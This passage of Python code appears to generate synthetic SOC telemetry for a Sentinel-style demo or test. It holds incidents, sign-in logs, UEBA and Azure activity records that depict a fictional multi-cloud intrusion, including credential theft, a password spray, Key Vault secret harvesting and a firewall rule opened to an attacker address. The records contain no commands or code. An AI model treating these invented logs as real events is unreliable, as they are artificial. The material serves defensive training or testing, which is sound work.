                "alertsCount": 2,
                "tactics": ["CredentialAccess", "Collection", "Exfiltration", "CommandAndControl"],
                "techniques": ["T1552.005", "T1530", "T1560.001", "T1041"],
                "alertProductNames": ["Microsoft Defender for Endpoint", "Microsoft Defender for Cloud", "Microsoft Sentinel"],
            },
        },
        {
            "TimeGenerated": ago(hours=1, minutes=25),
            "IncidentNumber": 4821,
            "IncidentName": "00000000-0000-4000-8000-000000004821",
            "Title": "Operation CloudPivot: Multi-Stage AWS EC2 Role Exfiltration to Entra ID & Key Vault",
            "Description": (
                f"Correlated multi-cloud intrusion originating from {ATTACKER_IP}: TCP/8443 exploitation on "
                f"{VICTIM_HOST} ({VICTIM_AWS_IP}), IMDSv1 theft of ProdWorkerRole, AWS Secrets Manager & S3 "
                f"exfiltration, password spray + token sign-in against VIP user {VICTIM_UPN}, and SecretGet "
                f"harvesting on {KEYVAULT_NAME}."
            ),
            "Severity": "High",
            "Status": "Active",
            "Classification": "",
            "ClassificationReason": "",
            "ClassificationComment": "",
            "Owner": {"userPrincipalName": "soc-lead@contoso.com", "assignedTo": "SOC Tier-2 Lead"},
            "AlertIds": [a["SystemAlertId"] for a in cloudpivot_alerts],
            "Labels": [{"labelName": "CloudPivot"}, {"labelName": "MultiCloud"}, {"labelName": "VIP"}, {"labelName": "CrownJewel"}],
            "FirstActivityTime": ago(hours=3, minutes=35),
            "LastActivityTime": ago(hours=1, minutes=28),
            "CreatedTime": ago(hours=3, minutes=15),
            "LastModifiedTime": ago(hours=1, minutes=25),
            "ClosedTime": "",
            "AdditionalData": {
                "alertsCount": len(cloudpivot_alerts),
                "tactics": ["Reconnaissance", "InitialAccess", "CredentialAccess", "LateralMovement", "Collection", "Exfiltration", "CommandAndControl"],
                "techniques": ["T1595", "T1190", "T1552.005", "T1078", "T1110", "T1550.001", "T1530", "T1555.006"],
                "alertProductNames": ["AWS GuardDuty", "Microsoft Defender for Endpoint", "Microsoft Sentinel", "Microsoft Defender for Key Vault"],
            },
        },
        {
            "TimeGenerated": ago(hours=5, minutes=5),
            "IncidentNumber": 4819,
            "IncidentName": "00000000-0000-4000-8000-000000004819",
            "Title": "Impossible Travel Sign-In Activity — marcus@contoso.com",
            "Description": "User marcus@contoso.com authenticated from Singapore 22 minutes after New York corporate VPN session.",
            "Severity": "Medium",
            "Status": "New",
            "Classification": "",
            "ClassificationReason": "",
            "ClassificationComment": "",
            "Owner": {"userPrincipalName": "", "assignedTo": "Unassigned"},
            "AlertIds": ["alert-4819-01"],
            "Labels": [{"labelName": "Identity"}],
            "FirstActivityTime": ago(hours=5, minutes=30),
            "LastActivityTime": ago(hours=5, minutes=10),
            "CreatedTime": ago(hours=5, minutes=8),
            "LastModifiedTime": ago(hours=5, minutes=5),
            "ClosedTime": "",
            "AdditionalData": {
                "alertsCount": 1,
                "tactics": ["InitialAccess"],
                "techniques": ["T1078"],
                "alertProductNames": ["Microsoft Entra ID Protection"],
            },
        },
        {
            "TimeGenerated": ago(hours=6, minutes=15),
            "IncidentNumber": 4818,
            "IncidentName": "00000000-0000-4000-8000-000000004818",
            "Title": f"External Port Scan from Authorized Qualys Scanner ({SCANNER_IP})",
            "Description": f"Perimeter scan detected from {SCANNER_IP}; confirmed in AuthorizedScanners watchlist.",
            "Severity": "Low",
            "Status": "Closed",
            "Classification": "BenignPositive",
            "ClassificationReason": "SuspiciousButExpected",
            "ClassificationComment": "Verified scheduled Qualys vulnerability scan in AuthorizedScanners watchlist.",
            "Owner": {"userPrincipalName": "tier1@contoso.com", "assignedTo": "SOC Tier-1"},
            "AlertIds": [],
            "Labels": [{"labelName": "AuthorizedScanner"}],
            "FirstActivityTime": ago(hours=6, minutes=40),
            "LastActivityTime": ago(hours=6, minutes=20),
            "CreatedTime": ago(hours=6, minutes=35),
            "LastModifiedTime": ago(hours=6, minutes=15),
            "ClosedTime": ago(hours=6, minutes=15),
            "AdditionalData": {"alertsCount": 1, "tactics": ["Reconnaissance"], "techniques": ["T1595"]},
        },
        {
            "TimeGenerated": ago(days=2, hours=2, minutes=30),
            "IncidentNumber": 4814,
            "IncidentName": "00000000-0000-4000-8000-000000004814",
            "Title": "Suspicious AWS S3 Enumeration",
            "Description": f"True positive S3 enumeration and export access by ProdWorkerRole from external IP {ATTACKER_IP}.",
            "Severity": "Low",
            "Status": "Closed",
            "Classification": "TruePositive",
            "ClassificationReason": "SuspiciousActivity",
            "ClassificationComment": f"Confirmed unauthorized S3 enumeration from {ATTACKER_IP}.",
            "Owner": {"userPrincipalName": "soc-lead@contoso.com", "assignedTo": "SOC Tier-2 Lead"},
            "AlertIds": ["alert-s3-tp-4814"],
            "Labels": [{"labelName": "AWS"}, {"labelName": "S3"}],
            "FirstActivityTime": ago(days=2, hours=2, minutes=55),
            "LastActivityTime": ago(days=2, hours=2, minutes=50),
            "CreatedTime": ago(days=2, hours=2, minutes=48),
            "LastModifiedTime": ago(days=2, hours=2, minutes=30),
            "ClosedTime": ago(days=2, hours=2, minutes=30),
            "AdditionalData": {"alertsCount": 1, "tactics": ["Discovery", "Collection"], "techniques": ["T1619", "T1530"]},
        },
    ]
    for idx, inc_num in enumerate(fp_incident_numbers, start=1):
        incident_rows.append({
            "TimeGenerated": ago(days=idx, hours=2, minutes=25),
            "IncidentNumber": inc_num,
            "IncidentName": f"00000000-0000-4000-8000-00000000{inc_num}",
            "Title": "Suspicious AWS S3 Enumeration",
            "Description": "AWS S3 ListBuckets + GetObject activity by Nightly BackupRole (arn:aws:iam::123456789012:role/BackupRole) from 10.24.99.15.",
            "Severity": "Low",
            "Status": "Closed",
            "Classification": "FalsePositive",
            "ClassificationReason": "InaccurateData",
            "ClassificationComment": "Nightly scheduled AWS S3 backup service role BackupRole from internal subnet 10.24.99.15.",
            "Owner": {"userPrincipalName": "tier1@contoso.com", "assignedTo": "SOC Tier-1"},
            "AlertIds": [f"alert-s3-fp-{inc_num}"],
            "Labels": [{"labelName": "AWS"}, {"labelName": "RuleTuningCandidate"}],
            "FirstActivityTime": ago(days=idx, hours=2, minutes=2),
            "LastActivityTime": ago(days=idx, hours=2, minutes=8),
            "CreatedTime": ago(days=idx, hours=2, minutes=10),
            "LastModifiedTime": ago(days=idx, hours=2, minutes=25),
            "ClosedTime": ago(days=idx, hours=2, minutes=25),
            "AdditionalData": {"alertsCount": 1, "tactics": ["Discovery", "Collection"], "techniques": ["T1619", "T1530"]},
        })

    # Multi-domain & historical incidents (24h, 7d, 60d, 120d) for full queue & timeframe testing
    incident_rows.extend([
        {
            "TimeGenerated": ago(minutes=48),
            "IncidentNumber": 4824,
            "IncidentName": "00000000-0000-4000-8000-000000004824",
            "Title": "Entra ID & Defender for Cloud Apps: OAuth Token Replay & Executive SharePoint Exfiltration",
            "Description": "VIP executive account ciso@contoso.com replayed an OAuth session from anonymous proxy 198.51.100.133 and bulk-downloaded 14 confidential Board & M&A documents from SharePoint Online.",
            "Severity": "High",
            "Status": "New",
            "Classification": "",
            "ClassificationReason": "",
            "ClassificationComment": "",
            "Owner": {"userPrincipalName": "", "assignedTo": "Unassigned"},
            "AlertIds": ["alert-4824-oauth-exfil"],
            "Labels": [{"labelName": "SaaS"}, {"labelName": "VIP"}, {"labelName": "OAuth"}],
            "FirstActivityTime": ago(minutes=58),
            "LastActivityTime": ago(minutes=49),
            "CreatedTime": ago(minutes=50),
            "LastModifiedTime": ago(minutes=48),
            "ClosedTime": "",
            "AdditionalData": {
                "alertsCount": 1,
                "tactics": ["CredentialAccess", "Collection", "Exfiltration"],
                "techniques": ["T1528", "T1550.001", "T1530"],
                "alertProductNames": ["Microsoft Defender for Cloud Apps"],
            },
        },
        {
            "TimeGenerated": ago(hours=4, minutes=5),
            "IncidentNumber": 4823,
            "IncidentName": "00000000-0000-4000-8000-000000004823",
            "Title": "AWS GuardDuty & Kubernetes Runtime: Privileged Container cmdLauncher Execution & Image Drift",
            "Description": f"Container workload payments-worker on {VICTIM_HOST} executed privileged cmdLauncher binary under an unverified container image digest with outbound traffic to 198.51.100.133.",
            "Severity": "High",
            "Status": "Active",
            "Classification": "",
            "ClassificationReason": "",
            "ClassificationComment": "",
            "Owner": {"userPrincipalName": "priya@contoso.com", "assignedTo": "Priya Nair"},
            "AlertIds": ["alert-4823-k8s-cmdlauncher"],
            "Labels": [{"labelName": "Kubernetes"}, {"labelName": "AWS"}, {"labelName": "ContainerRuntime"}],
            "FirstActivityTime": ago(hours=4, minutes=22),
            "LastActivityTime": ago(hours=4, minutes=10),
            "CreatedTime": ago(hours=4, minutes=12),
            "LastModifiedTime": ago(hours=4, minutes=5),
            "ClosedTime": "",
            "AdditionalData": {
                "alertsCount": 1,
                "tactics": ["Execution", "PrivilegeEscalation"],
                "techniques": ["T1059.004", "T1611"],
                "alertProductNames": ["AWS GuardDuty"],
            },
        },
        {
            "TimeGenerated": ago(hours=19, minutes=55),
            "IncidentNumber": 4822,
            "IncidentName": "00000000-0000-4000-8000-000000004822",
            "Title": "GCP IAM Service Account Key Creation & BigQuery Bulk Export",
            "Description": f"External threat IP {ATTACKER_IP} invoked CreateServiceAccountKey on prod-bq-exporter@contoso-analytics-prod.iam.gserviceaccount.com and exported BigQuery dataset customer_ledger.",
            "Severity": "Medium",
            "Status": "Active",
            "Classification": "",
            "ClassificationReason": "",
            "ClassificationComment": "",
            "Owner": {"userPrincipalName": "soc-lead@contoso.com", "assignedTo": "SOC Tier-2 Lead"},
            "AlertIds": ["alert-4822-gcp-sakey"],
            "Labels": [{"labelName": "GCP"}, {"labelName": "MultiCloud"}, {"labelName": "BigQuery"}],
            "FirstActivityTime": ago(hours=20, minutes=18),
            "LastActivityTime": ago(hours=20, minutes=5),
            "CreatedTime": ago(hours=20, minutes=8),
            "LastModifiedTime": ago(hours=19, minutes=55),
            "ClosedTime": "",
            "AdditionalData": {
                "alertsCount": 1,
                "tactics": ["Persistence", "Exfiltration"],
                "techniques": ["T1098.001", "T1537"],
                "alertProductNames": ["Google Cloud Security Command Center"],
            },
        },
        {
            "TimeGenerated": ago(days=6, hours=2, minutes=40),
            "IncidentNumber": 4817,
            "IncidentName": "00000000-0000-4000-8000-000000004817",
            "Title": f"Jump Host ASEP Registry Run-Key Persistence & Encoded PowerShell Pivot ({JUMP_HOST})",
            "Description": f"Confirmed registry Run-key persistence (HKLM\\...\\Run\\AzureSyncHelper) added via hidden PowerShell on {JUMP_HOST}; remediated and host isolated.",
            "Severity": "High",
            "Status": "Closed",
            "Classification": "TruePositive",
            "ClassificationReason": "SuspiciousActivity",
            "ClassificationComment": "Confirmed malicious Run-key persistence; registry entry removed and credentials rotated.",
            "Owner": {"userPrincipalName": "soc-lead@contoso.com", "assignedTo": "SOC Tier-2 Lead"},
            "AlertIds": ["alert-4817-asep-runkey"],
            "Labels": [{"labelName": "Endpoint"}, {"labelName": "Persistence"}],
            "FirstActivityTime": ago(days=6, hours=3, minutes=20),
            "LastActivityTime": ago(days=6, hours=3, minutes=10),
            "CreatedTime": ago(days=6, hours=3, minutes=12),
            "LastModifiedTime": ago(days=6, hours=2, minutes=40),
            "ClosedTime": ago(days=6, hours=2, minutes=40),
            "AdditionalData": {
                "alertsCount": 1,
                "tactics": ["Persistence", "Execution"],
                "techniques": ["T1547.001", "T1059.001"],
                "alertProductNames": ["Microsoft Defender for Endpoint"],
            },
        },
        {
            "TimeGenerated": ago(days=48, hours=3),
            "IncidentNumber": 4792,
            "IncidentName": "00000000-0000-4000-8000-000000004792",
            "Title": "Palo Alto PAN-OS Outbound C2 Beaconing Over Non-Standard TLS Port 9443",
            "Description": "Periodic 60-second TLS C2 beaconing from dmz-webhook-01 through fw-dc-01 to 198.51.100.141:9443; contained via PAN-OS EDL block and VM reimage.",
            "Severity": "High",
            "Status": "Closed",
            "Classification": "TruePositive",
            "ClassificationReason": "SuspiciousActivity",
            "ClassificationComment": "Blocked 198.51.100.141 on PAN-OS External Dynamic List and rebuilt dmz-webhook-01.",
            "Owner": {"userPrincipalName": "priya@contoso.com", "assignedTo": "Priya Nair"},
            "AlertIds": ["alert-4792-panos-c2"],
            "Labels": [{"labelName": "Network"}, {"labelName": "PAN-OS"}, {"labelName": "C2"}],
            "FirstActivityTime": ago(days=48, hours=5),
            "LastActivityTime": ago(days=48, hours=4),
            "CreatedTime": ago(days=48, hours=4, minutes=15),
            "LastModifiedTime": ago(days=48, hours=3),
            "ClosedTime": ago(days=48, hours=3),
            "AdditionalData": {
                "alertsCount": 1,
                "tactics": ["CommandAndControl"],
                "techniques": ["T1071.001", "T1571"],
                "alertProductNames": ["Palo Alto Networks PAN-OS"],
            },
        },
        {
            "TimeGenerated": ago(days=115, hours=1),
            "IncidentNumber": 4740,
            "IncidentName": "00000000-0000-4000-8000-000000004740",
            "Title": "Authorized Purple-Team Kerberoasting & AKS Pod Exec Simulation (Q3 Exercise)",
            "Description": "Scheduled Q3 purple-team validation exercise testing SPN RC4 ticket requests and AKS privileged pod exec detections.",
            "Severity": "High",
            "Status": "Closed",
            "Classification": "BenignPositive",
            "ClassificationReason": "SuspiciousButExpected",
            "ClassificationComment": "Validated against Change Request CHG-2026-0819 (Q3 Purple-Team Detection Exercise).",
            "Owner": {"userPrincipalName": "soc-lead@contoso.com", "assignedTo": "SOC Tier-2 Lead"},
            "AlertIds": ["alert-4740-purpleteam"],
            "Labels": [{"labelName": "PurpleTeam"}, {"labelName": "Historical"}],
            "FirstActivityTime": ago(days=115, hours=3),
            "LastActivityTime": ago(days=115, hours=2),
            "CreatedTime": ago(days=115, hours=2, minutes=10),
            "LastModifiedTime": ago(days=115, hours=1),
            "ClosedTime": ago(days=115, hours=1),
            "AdditionalData": {
                "alertsCount": 1,
                "tactics": ["CredentialAccess", "Execution"],
                "techniques": ["T1558.003", "T1609"],
                "alertProductNames": ["Microsoft Sentinel"],
            },
        },
    ])

    # ------------------------------------------------------------------ 4. SigninLogs, NonInteractive, AuditLogs
    signin_rows: list[dict[str, Any]] = []
    # 18 failed sign-ins (ResultType == "50126") for alex@contoso.com from 198.51.100.77
    for attempt in range(18):
        signin_rows.append({
            "TimeGenerated": ago(hours=2, minutes=35, seconds=-(attempt * 15)),
            "UserPrincipalName": VICTIM_UPN,
            "UserDisplayName": "Alex Rivera",
            "UserId": "00000000-0000-4000-8000-00000000a1e8",
            "IPAddress": ATTACKER_IP,
            "ResultType": "50126",
            "ResultDescription": "Invalid username or password, or invalid on-premises username or password.",
            "AppDisplayName": "Azure CLI",
            "ClientAppUsed": "Mobile Apps and Desktop clients",
            "ConditionalAccessStatus": "notApplied",
            "RiskLevelDuringSignIn": "high",
            "Location": "NL",
            "LocationDetails": {"countryOrRegion": "NL", "city": "Amsterdam", "state": "North Holland"},
            "MfaDetail": {},
            "UserAgent": "python-requests/2.32.3 azure-cli/2.65.0",
            "CorrelationId": f"corr-fail-alex-{attempt:02d}",
        })
    # 1 successful sign-in (ResultType == "0") for alex@contoso.com from 198.51.100.77
    signin_rows.append({
        "TimeGenerated": ago(hours=2, minutes=15),
        "UserPrincipalName": VICTIM_UPN,
        "UserDisplayName": "Alex Rivera",
        "UserId": "00000000-0000-4000-8000-00000000a1e8",
        "IPAddress": ATTACKER_IP,
        "ResultType": "0",
        "ResultDescription": "Success",
        "AppDisplayName": "Azure CLI",
        "ClientAppUsed": "Mobile Apps and Desktop clients",
        "ConditionalAccessStatus": "notApplied",
        "RiskLevelDuringSignIn": "high",
        "Location": "NL",
        "LocationDetails": {"countryOrRegion": "NL", "city": "Amsterdam", "state": "North Holland"},
        "MfaDetail": {"authMethod": "Token / Synced Credential", "authDetail": "Non-MFA legacy CLI flow"},
        "UserAgent": "AZURECLI/2.65.0 azsdk-python-identity/1.19.0",
        "CorrelationId": "corr-success-alex-cloudpivot",
    })
    # Impossible travel sign-ins for marcus@contoso.com
    signin_rows.extend([
        {
            "TimeGenerated": ago(hours=5, minutes=34),
            "UserPrincipalName": "marcus@contoso.com",
            "UserDisplayName": "Marcus Vance",
            "UserId": "00000000-0000-4000-8000-00000000b202",
            "IPAddress": "203.0.113.15",
            "ResultType": "0",
            "ResultDescription": "Success",
            "AppDisplayName": "Microsoft Office 365",
            "ClientAppUsed": "Browser",
            "ConditionalAccessStatus": "success",
            "RiskLevelDuringSignIn": "none",
            "Location": "US",
            "LocationDetails": {"countryOrRegion": "US", "city": "New York", "state": "NY"},
            "MfaDetail": {"authMethod": "Microsoft Authenticator"},
            "UserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "CorrelationId": "corr-marcus-ny",
        },
        {
            "TimeGenerated": ago(hours=5, minutes=12),
            "UserPrincipalName": "marcus@contoso.com",
            "UserDisplayName": "Marcus Vance",
            "UserId": "00000000-0000-4000-8000-00000000b202",
            "IPAddress": "198.51.100.204",
            "ResultType": "0",
            "ResultDescription": "Success",
            "AppDisplayName": "Microsoft Office 365",
            "ClientAppUsed": "Browser",
            "ConditionalAccessStatus": "success",
            "RiskLevelDuringSignIn": "medium",
            "Location": "SG",
            "LocationDetails": {"countryOrRegion": "SG", "city": "Singapore", "state": "SG"},
            "MfaDetail": {"authMethod": "Previously satisfied"},
            "UserAgent": "Mozilla/5.0 (X11; Linux x86_64)",
            "CorrelationId": "corr-marcus-sg",
        },
    ])
    # Normal corporate sign-ins (45 rows)
    corp_users = [
        (VICTIM_UPN, "Alex Rivera", "203.0.113.10"),
        ("priya@contoso.com", "Priya Nair", "203.0.113.11"),
        ("sara@contoso.com", "Sara Lindqvist", "203.0.113.12"),
        ("devon@contoso.com", "Devon Brooks", "203.0.113.13"),
        ("chen@contoso.com", "Chen Wei", "203.0.113.14"),
    ]
    for idx in range(45):
        upn, dname, cip = corp_users[idx % len(corp_users)]
        signin_rows.append({
            "TimeGenerated": ago(hours=(idx % 20) + 4, minutes=(idx * 7) % 59),
            "UserPrincipalName": upn,
            "UserDisplayName": dname,
            "UserId": f"00000000-0000-4000-8000-00000000c{idx % 5:03d}",
            "IPAddress": cip,
            "ResultType": "0",
            "ResultDescription": "Success",
            "AppDisplayName": "Azure Portal" if idx % 2 == 0 else "Microsoft Teams",
            "ClientAppUsed": "Browser",
            "ConditionalAccessStatus": "success",
            "RiskLevelDuringSignIn": "none",
            "Location": "US",
            "LocationDetails": {"countryOrRegion": "US", "city": "Chicago", "state": "IL"},
            "MfaDetail": {"authMethod": "FIDO2 security key"},
            "UserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edg/131.0",
            "CorrelationId": f"corr-corp-{idx:03d}",
        })

    noninteractive_rows: list[dict[str, Any]] = []
    for idx, res_name in enumerate(
        ("Azure Resource Manager", "Azure Key Vault", "Microsoft Graph", "Azure Resource Manager", "Azure Key Vault", "Azure Resource Manager")
    ):
        noninteractive_rows.append({
            "TimeGenerated": ago(hours=2, minutes=10 - idx * 4),
            "UserPrincipalName": VICTIM_UPN,
            "IPAddress": ATTACKER_IP,
            "ResultType": "0",
            "AppDisplayName": "Azure CLI",
            "ResourceDisplayName": res_name,
            "ClientAppUsed": "Mobile Apps and Desktop clients",
            "ConditionalAccessStatus": "notApplied",
            "Location": "NL",
            "UserAgent": "AZURECLI/2.65.0",
            "CorrelationId": f"corr-ni-alex-{idx:02d}",
        })
    for idx in range(30):
        upn, _, cip = corp_users[idx % len(corp_users)]
        noninteractive_rows.append({
            "TimeGenerated": ago(hours=(idx % 18) + 1, minutes=(idx * 5) % 59),
            "UserPrincipalName": upn,
            "IPAddress": cip,
            "ResultType": "0",
            "AppDisplayName": "Microsoft Office",
            "ResourceDisplayName": "Microsoft Graph",
            "ClientAppUsed": "Mobile Apps and Desktop clients",
            "ConditionalAccessStatus": "success",
            "Location": "US",
            "UserAgent": "OneDrive/24.201",
            "CorrelationId": f"corr-ni-corp-{idx:03d}",
        })

    audit_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=2, minutes=11),
            "OperationName": "UserLoggedInWithAnomalousToken",
            "Category": "UserManagement",
            "Result": "success",
            "UserPrincipalName": VICTIM_UPN,
            "IPAddress": ATTACKER_IP,
            "InitiatedBy": {"user": {"userPrincipalName": VICTIM_UPN, "ipAddress": ATTACKER_IP}},
            "TargetResources": [{"displayName": "contoso-entra-sync", "type": "ServicePrincipal"}],
            "CorrelationId": "corr-audit-cp-01",
        },
        {
            "TimeGenerated": ago(hours=2, minutes=4),
            "OperationName": "Read service principal properties",
            "Category": "ApplicationManagement",
            "Result": "success",
            "UserPrincipalName": VICTIM_UPN,
            "IPAddress": ATTACKER_IP,
            "InitiatedBy": {"user": {"userPrincipalName": VICTIM_UPN, "ipAddress": ATTACKER_IP}},
            "TargetResources": [{"displayName": "contoso-entra-sync", "type": "Application"}],
            "CorrelationId": "corr-audit-cp-02",
        },
    ]
    for idx in range(18):
        upn, _, cip = corp_users[idx % len(corp_users)]
        audit_rows.append({
            "TimeGenerated": ago(hours=idx + 4, minutes=20),
            "OperationName": "Update group" if idx % 2 == 0 else "Add member to role completed (PIM activation)",
            "Category": "GroupManagement" if idx % 2 == 0 else "RoleManagement",
            "Result": "success",
            "UserPrincipalName": upn,
            "IPAddress": cip,
            "InitiatedBy": {"user": {"userPrincipalName": upn, "ipAddress": cip}},
            "TargetResources": [{"displayName": "Cloud-Platform-Ops", "type": "Group"}],
            "CorrelationId": f"corr-audit-corp-{idx:02d}",
        })

    # ------------------------------------------------------------------ 5. BehaviorAnalytics
    ueba_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=2, minutes=14),
            "UserPrincipalName": VICTIM_UPN,
            "UserName": "alex",
            "SourceIPAddress": ATTACKER_IP,
            "SourceIPLocation": "Netherlands",
            "ActionType": "Sign-in",
            "ActivityType": "LogOn",
            "InvestigationPriority": 8,
            "ActivityInsights": {
                "FirstTimeISP": True,
                "FirstTimeCountry": True,
                "UncommonAppForUser": True,
                "ThreatIndicatorMatch": True,
            },
            "UsersInsights": {"IsVIPUser": True, "BlastRadius": "High", "Department": "Cloud Platform Engineering"},
            "DevicesInsights": {"ThreatIntelMatchType": "IP"},
        },
        {
            "TimeGenerated": ago(hours=2, minutes=30),
            "UserPrincipalName": VICTIM_UPN,
            "UserName": "alex",
            "SourceIPAddress": ATTACKER_IP,
            "SourceIPLocation": "Netherlands",
            "ActionType": "Sign-in",
            "ActivityType": "FailedLogOn",
            "InvestigationPriority": 7,
            "ActivityInsights": {"FirstTimeISP": True, "FirstTimeCountry": True, "HighFailureVolume": True},
            "UsersInsights": {"IsVIPUser": True, "BlastRadius": "High"},
            "DevicesInsights": {},
        },
        {
            "TimeGenerated": ago(hours=5, minutes=11),
            "UserPrincipalName": "marcus@contoso.com",
            "UserName": "marcus",
            "SourceIPAddress": "198.51.100.204",
            "SourceIPLocation": "Singapore",
            "ActionType": "Sign-in",
            "ActivityType": "LogOn",
            "InvestigationPriority": 5,
            "ActivityInsights": {"FirstTimeCountry": True, "ImpossibleTravel": True},
            "UsersInsights": {"IsVIPUser": False, "BlastRadius": "Medium"},
            "DevicesInsights": {},
        },
    ]
    for idx in range(15):
        upn, _, cip = corp_users[idx % len(corp_users)]
        ueba_rows.append({
            "TimeGenerated": ago(hours=idx + 6, minutes=15),
            "UserPrincipalName": upn,
            "UserName": upn.split("@", 1)[0],
            "SourceIPAddress": cip,
            "SourceIPLocation": "United States",
            "ActionType": "Sign-in",
            "ActivityType": "LogOn",
            "InvestigationPriority": 1 if idx % 3 else 2,
            "ActivityInsights": {"FirstTimeISP": False, "FirstTimeCountry": False},
            "UsersInsights": {"IsVIPUser": upn == VICTIM_UPN},
            "DevicesInsights": {},
        })

    # ------------------------------------------------------------------ 6. AzureActivity & AzureDiagnostics
    az_activity_ops = [
        ("MICROSOFT.RESOURCES/SUBSCRIPTIONS/READ", "rg-contoso-nonprod", "MICROSOFT.RESOURCES"),
        ("MICROSOFT.RESOURCES/SUBSCRIPTIONS/RESOURCEGROUPS/READ", "rg-contoso-nonprod", "MICROSOFT.RESOURCES"),
        ("MICROSOFT.KEYVAULT/VAULTS/READ", "rg-contoso-nonprod", "MICROSOFT.KEYVAULT"),
        ("MICROSOFT.AUTHORIZATION/ROLEASSIGNMENTS/READ", "rg-contoso-nonprod", "MICROSOFT.AUTHORIZATION"),
        ("MICROSOFT.NETWORK/NETWORKSECURITYGROUPS/READ", "rg-contoso-corp", "MICROSOFT.NETWORK"),
        ("MICROSOFT.COMPUTE/VIRTUALMACHINES/READ", "rg-contoso-corp", "MICROSOFT.COMPUTE"),
    ]
    az_activity_rows: list[dict[str, Any]] = []
    for idx, (op_val, rg, rp) in enumerate(az_activity_ops):
        az_activity_rows.append({
            "TimeGenerated": ago(hours=1, minutes=55 - idx * 2),
            "OperationNameValue": op_val,
            "CategoryValue": "Administrative",
            "ActivityStatusValue": "Success",
            "Caller": VICTIM_UPN,
            "CallerIpAddress": ATTACKER_IP,
            "SubscriptionId": DEMO_SUBSCRIPTION_ID,
            "ResourceGroup": rg,
            "ResourceProviderValue": rp,
            "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/{rg}/providers/{rp}/{KEYVAULT_NAME if 'KEYVAULT' in rp else JUMP_HOST}",
            "Properties": {"statusCode": "OK", "caller": VICTIM_UPN},
        })
    for idx in range(24):
        az_activity_rows.append({
            "TimeGenerated": ago(hours=idx + 3, minutes=30),
            "OperationNameValue": "MICROSOFT.OPERATIONALINSIGHTS/WORKSPACES/SAVEDSEARCHES/WRITE" if idx % 4 == 0 else "MICROSOFT.COMPUTE/VIRTUALMACHINES/START/ACTION",
            "CategoryValue": "Administrative",
            "ActivityStatusValue": "Success",
            "Caller": "priya@contoso.com",
            "CallerIpAddress": "203.0.113.11",
            "SubscriptionId": DEMO_SUBSCRIPTION_ID,
            "ResourceGroup": DEMO_RESOURCE_GROUP,
            "ResourceProviderValue": "MICROSOFT.OPERATIONALINSIGHTS",
            "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/{DEMO_RESOURCE_GROUP}/providers/Microsoft.OperationalInsights/workspaces/{DEMO_WORKSPACE_ID}",
            "Properties": {"statusCode": "OK"},
        })

    az_activity_rows.extend([
        {
            "TimeGenerated": ago(minutes=22),
            "OperationNameValue": "MICROSOFT.COMPUTE/VIRTUALMACHINES/RUNCOMMAND/ACTION",
            "CategoryValue": "Administrative",
            "ActivityStatusValue": "Success",
            "Caller": VICTIM_UPN,
            "CallerIpAddress": ATTACKER_IP,
            "SubscriptionId": DEMO_SUBSCRIPTION_ID,
            "ResourceGroup": "rg-contoso-azure-prod",
            "ResourceProviderValue": "MICROSOFT.COMPUTE",
            "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-azure-prod/providers/Microsoft.Compute/virtualMachines/{AZURE_VM_HOST}",
            "Properties": {"statusCode": "OK", "caller": VICTIM_UPN, "commandId": "RunShellScript"},
        },
        {
            "TimeGenerated": ago(minutes=15),
            "OperationNameValue": "MICROSOFT.STORAGE/STORAGEACCOUNTS/LISTKEYS/ACTION",
            "CategoryValue": "Administrative",
            "ActivityStatusValue": "Success",
            "Caller": AZURE_VM_MI_NAME,
            "CallerIpAddress": ATTACKER_IP,
            "SubscriptionId": DEMO_SUBSCRIPTION_ID,
            "ResourceGroup": "rg-contoso-azure-prod",
            "ResourceProviderValue": "MICROSOFT.STORAGE",
            "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-azure-prod/providers/Microsoft.Storage/storageAccounts/{AZURE_PROD_STORAGE}",
            "Properties": {"statusCode": "OK", "caller": AZURE_VM_MI_NAME},
        },
        {
            "TimeGenerated": ago(minutes=7),
            "OperationNameValue": "MICROSOFT.NETWORK/NETWORKSECURITYGROUPS/SECURITYRULES/WRITE",
            "CategoryValue": "Administrative",
            "ActivityStatusValue": "Success",
            "Caller": VICTIM_UPN,
            "CallerIpAddress": ATTACKER_IP,
            "SubscriptionId": DEMO_SUBSCRIPTION_ID,
            "ResourceGroup": "rg-contoso-azure-prod",
            "ResourceProviderValue": "MICROSOFT.NETWORK",
            "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-azure-prod/providers/Microsoft.Network/networkSecurityGroups/nsg-azure-prod-data/securityRules/Allow-Temp-Diag-8443",
            "Properties": {"statusCode": "Created", "destinationPortRange": "8443", "sourceAddressPrefix": ATTACKER_IP},
        },
    ])

    prod_kv_secrets = [
        ("sql-prod-tde-protector", 18),
        ("stripe-live-settlement-key", 17),
        ("entra-b2c-signing-cert", 16),
    ]
    kv_secrets = [
        "staging-db-connstring",
        "api-jwt-signing-key",
        "redis-cluster-password",
        "partner-webhook-hmac",
        "storage-sas-master",
        "entra-sync-client-secret",
    ]
    az_diag_rows: list[dict[str, Any]] = []
    for idx, sec_name in enumerate(kv_secrets):
        az_diag_rows.append({
            "TimeGenerated": ago(hours=1, minutes=42 - idx),
            "ResourceProvider": "MICROSOFT.KEYVAULT",
            "ResourceType": "VAULTS",
            "Resource": KEYVAULT_NAME,
            "ResourceGroup": "rg-contoso-nonprod",
            "Category": "AuditEvent",
            "OperationName": "SecretGet",
            "ResultType": "Success",
            "CallerIPAddress": ATTACKER_IP,
            "identity_claim_upn_s": VICTIM_UPN,
            "id_s": f"https://{KEYVAULT_NAME}.vault.azure.net/secrets/{sec_name}",
            "httpStatusCode_d": 200,
            "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-nonprod/providers/Microsoft.KeyVault/vaults/{KEYVAULT_NAME}",
        })
    az_diag_rows.append({
        "TimeGenerated": ago(hours=1, minutes=44),
        "ResourceProvider": "MICROSOFT.KEYVAULT",
        "ResourceType": "VAULTS",
        "Resource": KEYVAULT_NAME,
